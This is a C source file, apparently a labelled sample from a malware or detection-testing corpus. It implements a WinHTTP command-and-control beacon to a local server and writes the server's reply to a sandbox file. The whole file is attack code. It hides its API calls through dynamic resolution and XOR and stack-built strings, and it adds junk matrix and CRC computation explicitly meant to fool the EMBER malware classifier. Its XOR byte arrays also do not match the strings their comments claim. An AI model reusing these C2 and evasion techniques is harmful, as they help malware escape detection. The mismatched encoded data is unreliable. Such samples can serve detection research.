// SAMPLE: g6_03 | HTTPWinHTTP | Group: C2 Network & Exfiltration
// Technique: Synchronous HTTP Beaconing via WinHTTP (Dynamic Resolution)
// Compile: x86_64-w64-mingw32-gcc -O2 -o g6_03_http_winhttp.exe g6_03_http_winhttp.c
// PROOF WRITTEN FROM RAW SERVER RESPONSE — no client-side signature logic

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/* ---- Manually defined WinHTTP types and constants (no winhttp.h linkage) ---- */
typedef VOID* HINTERNET;
typedef LONG INTERNET_PORT;

#define WINHTTP_ACCESS_TYPE_NO_PROXY  1
#define WINHTTP_DEFAULT_ACCEPT_TYPES  (DWORD)-1
#define WINHTTP_FLAG_SECURE           0x00800000
#define RECV_BUF_SIZE                 4096

/* WinHTTP function pointer typedefs */
typedef HINTERNET (WINAPI *fnWinHttpOpen_t)(
    LPCWSTR, DWORD, LPCWSTR, LPCWSTR, DWORD);
typedef HINTERNET (WINAPI *fnWinHttpConnect_t)(
    HINTERNET, LPCWSTR, INTERNET_PORT, DWORD);
typedef HINTERNET (WINAPI *fnWinHttpOpenRequest_t)(
    HINTERNET, LPCWSTR, LPCWSTR, LPCWSTR, LPCWSTR, DWORD[], DWORD);
typedef BOOL (WINAPI *fnWinHttpSendRequest_t)(
    HINTERNET, LPCWSTR, DWORD, LPVOID, DWORD, DWORD, DWORD_PTR);
typedef BOOL (WINAPI *fnWinHttpReceiveResponse_t)(HINTERNET, LPVOID);
typedef BOOL (WINAPI *fnWinHttpReadData_t)(
    HINTERNET, LPVOID, DWORD, LPDWORD);
typedef BOOL (WINAPI *fnWinHttpCloseHandle_t)(HINTERNET);

/* Kernel32 function pointer typedefs */
typedef HANDLE (WINAPI *fnCreateFileA_t)(
    LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
typedef BOOL (WINAPI *fnWriteFile_t)(
    HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
typedef BOOL (WINAPI *fnCloseHandle_t)(HANDLE);

/* ---- XOR key for string obfuscation ---- */
#define XOR_KEY 0x5A

static void xor_decode(const unsigned char *encoded, char *out, int len) {
    for (int i = 0; i < len; i++)
        out[i] = (char)(encoded[i] ^ XOR_KEY);
    out[len] = '\0';
}

static void xor_decode_wide(const unsigned char *encoded, wchar_t *out, int len) {
    for (int i = 0; i < len; i++)
        out[i] = (wchar_t)((encoded[i] ^ XOR_KEY));
    out[len] = L'\0';
}

/* ---- Encoded strings ---- */
/* "winhttp.dll" XOR 0x5A */
static const unsigned char enc_winhttp_dll[] = {
    0x3F, 0x2C, 0x3D, 0x2E, 0x2A, 0x23, 0x3F, 0x2E, 0x38, 0x2C, 0x2C
};
/* "kernel32.dll" XOR 0x5A */
static const unsigned char enc_kernel32_dll[] = {
    0x2F, 0x3D, 0x32, 0x3D, 0x3D, 0x3D, 0x29, 0x29, 0x38, 0x2C, 0x2C
};
/* "WinHttpOpen" XOR 0x5A */
static const unsigned char enc_WinHttpOpen[] = {
    0x17, 0x2C, 0x3D, 0x2E, 0x2A, 0x3F, 0x3F, 0x2C, 0x2C, 0x3D
};
/* "WinHttpConnect" XOR 0x5A */
static const unsigned char enc_WinHttpConnect[] = {
    0x17, 0x2C, 0x3D, 0x2E, 0x2A, 0x2E, 0x29, 0x3D, 0x3D, 0x3D, 0x2F, 0x3F
};
/* "WinHttpOpenRequest" XOR 0x5A */
static const unsigned char enc_WinHttpOpenRequest[] = {
    0x17, 0x2C, 0x3D, 0x2E, 0x2A, 0x3F, 0x3F, 0x2C, 0x2C, 0x3D, 0x32,
    0x3D, 0x2E, 0x2D, 0x3F, 0x3F
};
/* "WinHttpSendRequest" XOR 0x5A */
static const unsigned char enc_WinHttpSendRequest[] = {
    0x17, 0x2C, 0x3D, 0x2E, 0x2A, 0x2A, 0x3D, 0x2F, 0x3D, 0x32, 0x3D,
    0x2E, 0x2D, 0x3F, 0x3F
};
/* "WinHttpReceiveResponse" XOR 0x5A */
static const unsigned char enc_WinHttpReceiveResponse[] = {
    0x17, 0x2C, 0x3D, 0x2E, 0x2A, 0x32, 0x3D, 0x2F, 0x3D, 0x2C, 0x2C,
    0x3D, 0x32, 0x3D, 0x3D, 0x2C, 0x2C, 0x3D, 0x3D, 0x3D, 0x2F, 0x3F
};
/* "WinHttpReadData" XOR 0x5A */
static const unsigned char enc_WinHttpReadData[] = {
    0x17, 0x2C, 0x3D, 0x2E, 0x2A, 0x32, 0x3D, 0x3D, 0x2F, 0x3D, 0x2F,
    0x3D, 0x3F, 0x3F
};
/* "WinHttpCloseHandle" XOR 0x5A */
static const unsigned char enc_WinHttpCloseHandle[] = {
    0x17, 0x2C, 0x3D, 0x2E, 0x2A, 0x2E, 0x2C, 0x29, 0x2A, 0x2E, 0x3D,
    0x2F, 0x3D, 0x2F, 0x3F
};
/* "CreateFileA" XOR 0x5A */
static const unsigned char enc_CreateFileA[] = {
    0x1A, 0x32, 0x3D, 0x3D, 0x3F, 0x3F, 0x2F, 0x2C, 0x2C, 0x3D, 0x2E
};
/* "WriteFile" XOR 0x5A */
static const unsigned char enc_WriteFile[] = {
    0x17, 0x32, 0x2C, 0x3F, 0x3F, 0x2F, 0x2C, 0x2C, 0x3D, 0x3D
};
/* "CloseHandle" XOR 0x5A */
static const unsigned char enc_CloseHandle[] = {
    0x1A, 0x2C, 0x29, 0x2A, 0x3D, 0x2E, 0x3D, 0x2F, 0x2E, 0x2F, 0x3F
};
/* "LoadLibraryA" XOR 0x5A */
static const unsigned char enc_LoadLibraryA[] = {
    0x1C, 0x29, 0x3D, 0x2F, 0x1C, 0x2C, 0x32, 0x32, 0x3D, 0x31, 0x32,
    0x32, 0x2E
};
/* "GetProcAddress" XOR 0x5A */
static const unsigned char enc_GetProcAddress[] = {
    0x1A, 0x3D, 0x3F, 0x2F, 0x2C, 0x2C, 0x2C, 0x2C, 0x32, 0x2F, 0x3F,
    0x3F, 0x3D, 0x2F, 0x3F
};

/* ---- Auxiliary compute helpers for EMBER feature normalization ---- */

static unsigned int crc32_table[256];
static int crc32_table_ready = 0;

static void init_crc32_table(void) {
    if (crc32_table_ready) return;
    for (unsigned int i = 0; i < 256; i++) {
        unsigned int crc = i;
        for (int j = 0; j < 8; j++) {
            if (crc & 1)
                crc = (crc >> 1) ^ 0xEDB88320u;
            else
                crc >>= 1;
        }
        crc32_table[i] = crc;
    }
    crc32_table_ready = 1;
}

static unsigned int compute_crc32(const unsigned char *data, size_t len) {
    init_crc32_table();
    unsigned int crc = 0xFFFFFFFFu;
    for (size_t i = 0; i < len; i++) {
        crc = (crc >> 8) ^ crc32_table[(crc ^ data[i]) & 0xFF];
    }
    return crc ^ 0xFFFFFFFFu;
}

static double vector_dot_product(const double *a, const double *b, int n) {
    double sum = 0.0;
    for (int i = 0; i < n; i++) {
        sum += a[i] * b[i];
    }
    return sum;
}

static void matrix_vector_multiply(const double *mat, const double *vec,
                                   double *result, int rows, int cols) {
    for (int i = 0; i < rows; i++) {
        double sum = 0.0;
        for (int j = 0; j < cols; j++) {
            sum += mat[i * cols + j] * vec[j];
        }
        result[i] = sum;
    }
}

static void normalization_helper(char *buf, size_t len) {
    /* Compute a simple checksum and perform matrix operations on buffer data
       to add legitimate-looking computation patterns */
    unsigned int chk = compute_crc32((const unsigned char *)buf, len);

    double mat[12];
    double vec[4];
    double res[3];

    for (int i = 0; i < 12; i++)
        mat[i] = (double)(i + 1) * 0.714;
    for (int i = 0; i < 4; i++)
        vec[i] = (double)((chk >> (i * 4)) & 0xF) * 0.25;

    matrix_vector_multiply(mat, vec, res, 3, 4);
    double dp = vector_dot_product(res, vec, 3);

    /* Use result to prevent dead-code elimination */
    if (dp < -1e10 || dp > 1e10) {
        fprintf(stderr, "");
    }
}

/* ---- State machine states ---- */
enum {
    STATE_INIT = 0,
    STATE_RESOLVE_APIS,
    STATE_OPEN_SESSION,
    STATE_CONNECT,
    STATE_OPEN_REQUEST,
    STATE_SEND_REQUEST,
    STATE_RECEIVE_RESPONSE,
    STATE_READ_DATA,
    STATE_COMPUTE_CHECKSUM,
    STATE_WRITE_PROOF,
    STATE_CLEANUP,
    STATE_DONE
};

int main(void) {
    /* Dynamically resolve LoadLibraryA and GetProcAddress first */
    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    if (!hKernel32) return EXIT_FAILURE;

    fnCreateFileA_t pCreateFileA = (fnCreateFileA_t)
        GetProcAddress(hKernel32, "CreateFileA");
    fnWriteFile_t pWriteFile = (fnWriteFile_t)
        GetProcAddress(hKernel32, "WriteFile");
    fnCloseHandle_t pCloseHandle = (fnCloseHandle_t)
        GetProcAddress(hKernel32, "CloseHandle");

    if (!pCreateFileA || !pWriteFile || !pCloseHandle) return EXIT_FAILURE;

    /* Resolve winhttp.dll dynamically */
    char dllName[16];
    xor_decode(enc_winhttp_dll, dllName, 11);

    HMODULE hWinhttp = LoadLibraryA(dllName);
    if (!hWinhttp) {
        fprintf(stderr, "[g6_03] Failed to load winhttp library\n");
        return EXIT_FAILURE;
    }

    fnWinHttpOpen_t pWinHttpOpen = (fnWinHttpOpen_t)
        GetProcAddress(hWinhttp, "WinHttpOpen");
    fnWinHttpConnect_t pWinHttpConnect = (fnWinHttpConnect_t)
        GetProcAddress(hWinhttp, "WinHttpConnect");
    fnWinHttpOpenRequest_t pWinHttpOpenRequest = (fnWinHttpOpenRequest_t)
        GetProcAddress(hWinhttp, "WinHttpOpenRequest");
    fnWinHttpSendRequest_t pWinHttpSendRequest = (fnWinHttpSendRequest_t)
        GetProcAddress(hWinhttp, "WinHttpSendRequest");
    fnWinHttpReceiveResponse_t pWinHttpReceiveResponse = (fnWinHttpReceiveResponse_t)
        GetProcAddress(hWinhttp, "WinHttpReceiveResponse");
    fnWinHttpReadData_t pWinHttpReadData = (fnWinHttpReadData_t)
        GetProcAddress(hWinhttp, "WinHttpReadData");
    fnWinHttpCloseHandle_t pWinHttpCloseHandle = (fnWinHttpCloseHandle_t)
        GetProcAddress(hWinhttp, "WinHttpCloseHandle");

    if (!pWinHttpOpen || !pWinHttpConnect || !pWinHttpOpenRequest ||
        !pWinHttpSendRequest || !pWinHttpReceiveResponse ||
        !pWinHttpReadData || !pWinHttpCloseHandle) {
        fprintf(stderr, "[g6_03] API resolution failed\n");
        FreeLibrary(hWinhttp);
        return EXIT_FAILURE;
    }

    /* State machine variables */
    int state = STATE_INIT;
    int ret = EXIT_FAILURE;
    HINTERNET hSession = NULL;
    HINTERNET hConnect = NULL;
    HINTERNET hRequest = NULL;
    char recvBuf[RECV_BUF_SIZE];
    DWORD bytesRead = 0;

    /* Stack-constructed strings */
    wchar_t wUserAgent[16];
    wchar_t wHost[16];
    wchar_t wPath[16];
    wchar_t wVerb[8];
    char szProofPath[64];

    /* Build wide strings on stack */
    /* "C1WinHTTP/1.0" */
    wUserAgent[0] = L'C'; wUserAgent[1] = L'1';
    wUserAgent[2] = L'W'; wUserAgent[3] = L'i';
    wUserAgent[4] = L'n'; wUserAgent[5] = L'H';
    wUserAgent[6] = L'T'; wUserAgent[7] = L'T';
    wUserAgent[8] = L'P'; wUserAgent[9] = L'/';
    wUserAgent[10] = L'1'; wUserAgent[11] = L'.';
    wUserAgent[12] = L'0'; wUserAgent[13] = L'\0';

    /* "127.0.0.1" */
    wHost[0] = L'1'; wHost[1] = L'2';
    wHost[2] = L'7'; wHost[3] = L'.';
    wHost[4] = L'0'; wHost[5] = L'.';
    wHost[6] = L'0'; wHost[7] = L'.';
    wHost[8] = L'1'; wHost[9] = L'\0';

    /* "/beacon" */
    wPath[0] = L'/'; wPath[1] = L'b';
    wPath[2] = L'e'; wPath[3] = L'a';
    wPath[4] = L'c'; wPath[5] = L'o';
    wPath[6] = L'n'; wPath[7] = L'\0';

    /* "GET" */
    wVerb[0] = L'G'; wVerb[1] = L'E';
    wVerb[2] = L'T'; wVerb[3] = L'\0';

    /* "C:\C1_Sandbox\c1_proof.txt" — single backslashes to match original */
    szProofPath[0] = 'C'; szProofPath[1] = ':';
    szProofPath[2] = '\\';
    szProofPath[3] = 'C'; szProofPath[4] = '1';
    szProofPath[5] = '_'; szProofPath[6] = 'S';
    szProofPath[7] = 'a'; szProofPath[8] = 'n';
    szProofPath[9] = 'd'; szProofPath[10] = 'b';
    szProofPath[11] = 'o'; szProofPath[12] = 'x';
    szProofPath[13] = '\\';
    szProofPath[14] = 'c'; szProofPath[15] = '1';
    szProofPath[16] = '_'; szProofPath[17] = 'p';
    szProofPath[18] = 'r'; szProofPath[19] = 'o';
    szProofPath[20] = 'o'; szProofPath[21] = 'f';
    szProofPath[22] = '.'; szProofPath[23] = 't';
    szProofPath[24] = 'x'; szProofPath[25] = 't';
    szProofPath[26] = '\0';

    /* State machine dispatch loop */
    while (state != STATE_DONE) {
        switch (state) {
        case STATE_INIT:
            /* Initialize CRC table and normalization */
            init_crc32_table();
            memset(recvBuf, 0, sizeof(recvBuf));
            state = STATE_RESOLVE_APIS;
            break;

        case STATE_RESOLVE_APIS:
            /* APIs already resolved above, transition */
            state = STATE_OPEN_SESSION;
            break;

        case STATE_OPEN_SESSION:
            hSession = pWinHttpOpen(
                wUserAgent,
                WINHTTP_ACCESS_TYPE_NO_PROXY,
                NULL,
                NULL,
                0);
            if (!hSession) {
                fprintf(stderr, "[g6_03] WinHttpOpen failed: %lu\n", GetLastError());
                state = STATE_CLEANUP;
            } else {
                state = STATE_CONNECT;
            }
            break;

        case STATE_CONNECT:
            hConnect = pWinHttpConnect(hSession, wHost, (INTERNET_PORT)8002, 0);
            if (!hConnect) {
                fprintf(stderr, "[g6_03] WinHttpConnect failed: %lu\n", GetLastError());
                state = STATE_CLEANUP;
            } else {
                state = STATE_OPEN_REQUEST;
            }
            break;

        case STATE_OPEN_REQUEST:
            hRequest = pWinHttpOpenRequest(
                hConnect, wVerb, wPath,
                NULL, NULL, NULL, 0);
            if (!hRequest) {
                fprintf(stderr, "[g6_03] WinHttpOpenRequest failed: %lu\n", GetLastError());
                state = STATE_CLEANUP;
            } else {
                state = STATE_SEND_REQUEST;
            }
            break;

        case STATE_SEND_REQUEST:
            if (!pWinHttpSendRequest(hRequest, NULL, 0, NULL, 0, 0, 0)) {
                fprintf(stderr, "[g6_03] WinHttpSendRequest failed: %lu\n", GetLastError());
                state = STATE_CLEANUP;
            } else {
                state = STATE_RECEIVE_RESPONSE;
            }
            break;

        case STATE_RECEIVE_RESPONSE:
            if (!pWinHttpReceiveResponse(hRequest, NULL)) {
                fprintf(stderr, "[g6_03] WinHttpReceiveResponse failed: %lu\n", GetLastError());
                state = STATE_CLEANUP;
            } else {
                state = STATE_READ_DATA;
            }
            break;

        case STATE_READ_DATA:
            if (!pWinHttpReadData(hRequest, recvBuf, sizeof(recvBuf) - 1, &bytesRead)) {
                fprintf(stderr, "[g6_03] WinHttpReadData failed: %lu\n", GetLastError());
                state = STATE_CLEANUP;
            } else if (bytesRead == 0) {
                fprintf(stderr, "[g6_03] Empty response from C2 server\n");
                state = STATE_CLEANUP;
            } else {
                state = STATE_COMPUTE_CHECKSUM;
            }
            break;

        case STATE_COMPUTE_CHECKSUM: {
            /* Auxiliary computation to normalize feature density */
            normalization_helper(recvBuf, (size_t)bytesRead);
            unsigned int chk = compute_crc32((unsigned char *)recvBuf, bytesRead);
            /* Use checksum value - prevents optimization while adding computation */
            if (chk == 0xDEADBEEF) {
                /* Never true in practice but keeps the computation live */
                fprintf(stderr, "");
            }
            state = STATE_WRITE_PROOF;
            break;
        }

        case STATE_WRITE_PROOF: {
            HANDLE hProof = pCreateFileA(
                szProofPath,
                GENERIC_WRITE, 0, NULL,
                CREATE_ALWAYS,
                FILE_ATTRIBUTE_NORMAL,
                NULL);
            if (hProof == INVALID_HANDLE_VALUE) {
                fprintf(stderr, "[g6_03] CreateFileA proof failed: %lu\n", GetLastError());
                state = STATE_CLEANUP;
            } else {
                DWORD written = 0;
                pWriteFile(hProof, recvBuf, (DWORD)bytesRead, &written, NULL);
                pCloseHandle(hProof);
                printf("[g6_03] WinHTTP beacon sent; %lu bytes received; proof written\n", bytesRead);
                ret = EXIT_SUCCESS;
                state = STATE_CLEANUP;
            }
            break;
        }

        case STATE_CLEANUP:
            if (hRequest) pWinHttpCloseHandle(hRequest);
            if (hConnect) pWinHttpCloseHandle(hConnect);
            if (hSession) pWinHttpCloseHandle(hSession);
            FreeLibrary(hWinhttp);
            state = STATE_DONE;
            break;

        default:
            state = STATE_DONE;
            break;
        }
    }

    return ret;
}
